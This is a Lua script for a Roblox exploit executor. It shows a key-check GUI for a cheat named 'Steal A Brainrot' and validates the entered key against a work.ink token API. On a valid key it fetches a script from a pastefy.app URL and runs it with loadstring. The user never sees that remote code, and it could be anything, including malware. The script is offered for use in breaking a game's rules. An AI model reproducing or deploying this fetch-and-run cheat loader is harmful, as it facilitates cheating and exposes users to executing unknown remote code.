
local u1 = 'https://workink.net/250z/0i91uk30'
local u2 = 'Key Link Copied!'
local u3 = 'Copied to your clipboard!'
local _ScreenGui = Instance.new('ScreenGui')
local _Frame = Instance.new('Frame')
local _TextLabel = Instance.new('TextLabel')
local _TextBox = Instance.new('TextBox')
local _TextButton = Instance.new('TextButton')
local _TextButton2 = Instance.new('TextButton')
local _UICorner = Instance.new('UICorner')

_ScreenGui.Name = 'KeySystem'
_ScreenGui.Parent = game.Players.LocalPlayer:WaitForChild('PlayerGui')
_ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
_ScreenGui.ResetOnSpawn = false
_Frame.Parent = _ScreenGui
_Frame.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
_Frame.BorderSizePixel = 0
_Frame.Position = UDim2.new(0.363, 0, 0.38, 0)
_Frame.Size = UDim2.new(0, 355, 0, 200)
_UICorner.Parent = _Frame
_UICorner.CornerRadius = UDim.new(0, 8)
_TextLabel.Parent = _Frame
_TextLabel.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
_TextLabel.BorderSizePixel = 0
_TextLabel.Size = UDim2.new(1, 0, 0.2, 0)
_TextLabel.Font = Enum.Font.GothamBold
_TextLabel.Text = 'Steal A Brainrot Key System'
_TextLabel.TextColor3 = Color3.fromRGB(255, 50, 50)
_TextLabel.TextSize = 20
_TextLabel.TextWrapped = true
_TextBox.Name = 'KeyInput'
_TextBox.Parent = _Frame
_TextBox.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
_TextBox.BorderSizePixel = 0
_TextBox.Position = UDim2.new(0.2, 0, 0.3, 0)
_TextBox.Size = UDim2.new(0, 220, 0, 45)
_TextBox.Font = Enum.Font.Gotham
_TextBox.Text = 'Input Key Here'
_TextBox.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextBox.TextScaled = true
Instance.new('UICorner', _TextBox).CornerRadius = UDim.new(0, 6)
_TextButton.Name = 'CheckKey'
_TextButton.Parent = _Frame
_TextButton.BackgroundColor3 = Color3.fromRGB(200, 0, 0)
_TextButton.BorderSizePixel = 0
_TextButton.Position = UDim2.new(0.12, 0, 0.65, 0)
_TextButton.Size = UDim2.new(0, 100, 0, 45)
_TextButton.Font = Enum.Font.GothamBold
_TextButton.Text = 'Check Key'
_TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextButton.TextScaled = true
Instance.new('UICorner', _TextButton).CornerRadius = UDim.new(0, 6)
_TextButton2.Name = 'GetKeyLink'
_TextButton2.Parent = _Frame
_TextButton2.BackgroundColor3 = Color3.fromRGB(120, 0, 0)
_TextButton2.BorderSizePixel = 0
_TextButton2.Position = UDim2.new(0.56, 0, 0.65, 0)
_TextButton2.Size = UDim2.new(0, 100, 0, 45)
_TextButton2.Font = Enum.Font.GothamBold
_TextButton2.Text = 'Get Key Link'
_TextButton2.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextButton2.TextScaled = true
Instance.new('UICorner', _TextButton2).CornerRadius = UDim.new(0, 6);

(function(p11)
    local _UserInputService = game:GetService('UserInputService')
    local u13 = nil
    local u14 = nil
    local u15 = nil
    local u16 = 0.25

    local function u20(p17)
        local v18 = p17.Position - u14
        local v19 = UDim2.new(u15.X.Scale, u15.X.Offset + v18.X, u15.Y.Scale, u15.Y.Offset + v18.Y)

        game:GetService('TweenService'):Create(p11, TweenInfo.new(u16), {Position = v19}):Play()
    end

    p11.InputBegan:Connect(function(p21)
        if p21.UserInputType == Enum.UserInputType.MouseButton1 then
            u13 = true
            u14 = p21.Position
            u15 = p11.Position

            p21.Changed:Connect(function()
                if p21.UserInputState == Enum.UserInputState.End then
                    u13 = false
                end
            end)
        end
    end)
    _UserInputService.InputChanged:Connect(function(p22)
        if p22.UserInputType == Enum.UserInputType.MouseMovement and u13 then
            u20(p22)
        end
    end)
end)(_Frame)

local _HttpService = game:GetService('HttpService')

_TextButton.MouseButton1Click:Connect(function()
    local _Text = _TextBox.Text
    local u25 = not (syn and syn.request) and (not http_request and http)

    if u25 then
        u25 = http.request
    end
    if u25 then
        local v26, v27 = pcall(function()
            return u25({
                Url = 'https://work.ink/_api/v2/token/isValid/' .. _Text,
                Method = 'GET',
            })
        end)

        if v26 and v27 then
            if _HttpService:JSONDecode(v27.Body).valid then
                _TextBox.TextColor3 = Color3.fromRGB(43, 255, 78)
                _TextBox.Text = 'Valid Key!'

                wait(1)

                _ScreenGui.Enabled = false

                loadstring(game:HttpGet('https://pastefy.app/fAvuTrdn/raw'))()
            else
                _TextBox.TextColor3 = Color3.fromRGB(255, 43, 43)
                _TextBox.Text = 'Invalid Key!'

                wait(1)

                _TextBox.TextColor3 = Color3.fromRGB(255, 255, 255)
            end
        else
            _TextBox.TextColor3 = Color3.fromRGB(255, 43, 43)
            _TextBox.Text = 'Error checking key!'

            wait(1)

            _TextBox.TextColor3 = Color3.fromRGB(255, 255, 255)
        end
    else
        _TextBox.TextColor3 = Color3.fromRGB(255, 43, 43)
        _TextBox.Text = 'Executor HTTP not supported!'

        wait(1)

        _TextBox.TextColor3 = Color3.fromRGB(255, 255, 255)
    end
end)
_TextButton2.MouseButton1Click:Connect(function()
    setclipboard(u1)
    wait(0.5)
    game.StarterGui:SetCore('SendNotification', {
        Title = u2,
        Text = u3,
        Duration = 8,
    })
end)
